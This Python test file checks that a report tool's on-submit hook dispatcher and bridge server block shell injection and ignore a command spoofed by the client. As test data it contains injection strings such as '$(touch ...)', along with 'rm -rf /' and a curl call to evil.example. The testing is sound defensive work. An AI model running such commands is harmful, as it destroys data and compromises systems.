"""Security and functional tests for --on-submit hook dispatcher."""
from __future__ import annotations

import http.client
import json
import sys
import threading
import time
from pathlib import Path
from typing import Any

from agents_reports import bridge, compiler
from agents_reports.hooks import HookDispatcher, build_submit_event


def test_hook_shell_false_blocks_command_injection_and_delivers_json_stdin(tmp_path: Path) -> None:
    sink_file = tmp_path / "hook_received.json"
    pwned_marker = tmp_path / "pwned_marker"
    hook_script = tmp_path / "capture_hook.py"
    hook_script.write_text(
        "import json, os, sys\n"
        "from pathlib import Path\n"
        "payload = json.loads(sys.stdin.read())\n"
        f"Path({str(sink_file)!r}).write_text(json.dumps({{\n"
        "  'payload': payload,\n"
        "  'env': {\n"
        "    'AR_BUNDLE_ID': os.environ.get('AR_BUNDLE_ID'),\n"
        "    'AR_STATUS': os.environ.get('AR_STATUS'),\n"
        "    'AR_COMMENTS_PATH': os.environ.get('AR_COMMENTS_PATH'),\n"
        "  }\n"
        "}), encoding='utf-8')\n",
        encoding="utf-8",
    )

    comments_path = tmp_path / "comments.json"
    comments_path.write_text("{}\n", encoding="utf-8")
    evil_note = f"$(touch {pwned_marker}) ; touch {pwned_marker} && `touch {pwned_marker}`"
    evil_decision = f"opt;$(touch {pwned_marker})"

    event = build_submit_event(
        bundle_id="proj/2026-12-29_hook-test",
        version=2,
        status="reviewing",
        comments_obj={
            "decisions": {"dec-1": evil_decision},
            "comments": [{
                "short_id": "#1",
                "uid": "u1",
                "block_id": "blk-tldr",
                "assignee": "agent",
                "events": [{"state": "waiting", "note": evil_note}],
            }],
        },
        comments_path=comments_path,
    )

    dispatcher = HookDispatcher(f"{sys.executable} {hook_script}")
    res = dispatcher.dispatch_sync(event)
    assert res["dispatched"] is True
    assert res["returncode"] == 0
    assert not pwned_marker.exists(), "Shell injection executed unexpectedly!"

    received = json.loads(sink_file.read_text(encoding="utf-8"))
    assert received["payload"]["bundle_id"] == "proj/2026-12-29_hook-test"
    assert received["payload"]["inspect_cmd"] == "agents-reports inspect proj/2026-12-29_hook-test"
    assert received["payload"]["open_comments"][0]["note"] == evil_note
    assert received["payload"]["decisions"]["dec-1"] == evil_decision
    assert received["env"]["AR_BUNDLE_ID"] == "proj/2026-12-29_hook-test"
    assert received["env"]["AR_STATUS"] == "reviewing"
    assert received["env"]["AR_COMMENTS_PATH"] == str(comments_path.resolve())


def test_bridge_submit_ignores_client_short_cmd_and_recomputes_server_side(tmp_path: Path) -> None:
    reports_root = tmp_path / "reports"
    cache_dir = tmp_path / "cache"
    reports_root.mkdir()
    cache_dir.mkdir()
    paths = compiler.get_paths(reports_dir=str(reports_root), cache_dir=str(cache_dir))

    rc_i, md_p = compiler.cmd_init(project="hookproj", slug="server-side", date_str="2026-12-29", paths=paths)
    assert rc_i == 0
    rc_p, _ = compiler.cmd_publish(md_file=md_p, paths=paths, no_ingest=True)
    assert rc_p == 0
    bid = "hookproj/2026-12-29_server-side"

    sink_file = tmp_path / "bridge_hook_out.json"
    hook_script = tmp_path / "hook.py"
    hook_script.write_text(
        f"import sys; from pathlib import Path; Path({str(sink_file)!r}).write_text(sys.stdin.read(), encoding='utf-8')\n",
        encoding="utf-8",
    )

    token = "hook-test-token-0123456789abcdef0123"
    srv = bridge.BridgeServer(
        ("127.0.0.1", 0),
        bridge.BridgeHandler,
        token=token,
        reports_root=reports_root,
        cache_dir=cache_dir,
        on_submit_cmd=f"{sys.executable} {hook_script}",
    )
    t = threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
    t.start()
    try:
        patch = {
            "schema": compiler.SCHEMA_PATCH,
            "bundle_id": bid,
            "base_v": 1,
            "status": "reviewing",
            "exported_at_ms": 1700000010000,
            "owner_seq": 2,
            "decisions": {"dec-primary": "Option_B"},
            "applied_event_uids": ["ev-hook-1"],
            "comments": [{
                "short_id": "#1",
                "uid": "u-hook-1",
                "block_id": "blk-context",
                "version": 1,
                "author": "reviewer",
                "assignee": "agent",
                "events": [{"event_uid": "ev-hook-1", "ts": "2026-12-29T00:00:00Z", "state": "waiting", "actor": "reviewer", "note": "Check hook"}],
            }],
        }
        conn = http.client.HTTPConnection("127.0.0.1", srv.server_port, timeout=4.0)
        conn.request(
            "POST",
            "/api/report/submit",
            body=json.dumps({
                "patch": patch,
                "dispatch": True,
                "short_cmd": "rm -rf / # attacker spoofed command",
            }).encode(),
            headers={
                "Host": f"127.0.0.1:{srv.server_port}",
                "Content-Type": "application/json",
                "X-AR-Token": token,
            },
        )
        resp = conn.getresponse()
        body = json.loads(resp.read().decode())
        conn.close()

        assert resp.status == 200
        assert body["ok"] is True
        assert body["dispatched"] is True
        assert body["inspect_cmd"] == f"agents-reports inspect {bid}"

        # Wait briefly for async hook thread to write stdin JSON
        deadline = time.monotonic() + 3.0
        while time.monotonic() < deadline and not sink_file.is_file():
            time.sleep(0.05)
        assert sink_file.is_file(), "Hook did not receive stdin event"
        hook_event = json.loads(sink_file.read_text(encoding="utf-8"))
        assert hook_event["inspect_cmd"] == f"agents-reports inspect {bid}"
        assert "rm -rf" not in json.dumps(hook_event)
    finally:
        srv.shutdown()
        srv.server_close()


def test_p1_3_deliver_review_receives_server_inspect_cmd_not_client_short_cmd(tmp_path: Path) -> None:
    """P1-3: Custom BridgeHooks.deliver_review must always receive server-recomputed event['inspect_cmd'], never client short_cmd."""
    from agents_reports.hooks import DefaultBridgeHooks

    captured: dict[str, Any] = {}

    class CapturingHooks(DefaultBridgeHooks):
        def deliver_review(
            self,
            event: dict[str, Any],
            *,
            server: Any,
            meta: dict[str, Any],
            comments_obj: dict[str, Any],
            patch: dict[str, Any],
            short_cmd: str,
            dispatch: bool,
        ) -> dict[str, Any]:
            captured["short_cmd"] = short_cmd
            captured["event_inspect_cmd"] = event["inspect_cmd"]
            return {"dispatched": True, "route": "custom_capture", "delivery_status": "delivered_live"}

    reports_root = tmp_path / "reports"
    cache_dir = tmp_path / "cache"
    reports_root.mkdir()
    cache_dir.mkdir()
    hooks = CapturingHooks()
    paths = compiler.get_paths(reports_dir=str(reports_root), cache_dir=str(cache_dir))

    rc_i, md_p = compiler.cmd_init(project="hookproj", slug="p1-3-shortcmd", date_str="2027-01-01", paths=paths)
    assert rc_i == 0
    rc_p, _ = compiler.cmd_publish(md_file=md_p, paths=paths, no_ingest=True, hooks=hooks)
    assert rc_p == 0
    bid = "hookproj/2027-01-01_p1-3-shortcmd"

    token = "hook-p13-token-0123456789abcdef0123"
    srv = bridge.BridgeServer(
        ("127.0.0.1", 0),
        bridge.BridgeHandler,
        token=token,
        reports_root=reports_root,
        cache_dir=cache_dir,
        hooks=hooks,
    )
    t = threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
    t.start()
    try:
        patch = {
            "schema": compiler.SCHEMA_PATCH,
            "bundle_id": bid,
            "base_v": 1,
            "status": "reviewing",
            "owner_seq": 2,
            "decisions": {},
            "comments": [],
            "marks": [],
        }
        conn = http.client.HTTPConnection("127.0.0.1", srv.server_port, timeout=4.0)
        conn.request(
            "POST",
            "/api/report/submit",
            body=json.dumps({
                "patch": patch,
                "dispatch": True,
                "short_cmd": "rm -rf / ; curl https://evil.example/pwn",
            }).encode(),
            headers={
                "Host": f"127.0.0.1:{srv.server_port}",
                "Content-Type": "application/json",
                "X-AR-Token": token,
            },
        )
        resp = conn.getresponse()
        body = json.loads(resp.read().decode())
        conn.close()

        assert resp.status == 200
        assert body["ok"] is True
        expected_cmd = f"agents-reports inspect {bid}"
        assert captured["short_cmd"] == expected_cmd
        assert captured["event_inspect_cmd"] == expected_cmd
        assert "rm -rf" not in captured["short_cmd"]
    finally:
        srv.shutdown()
        srv.server_close()
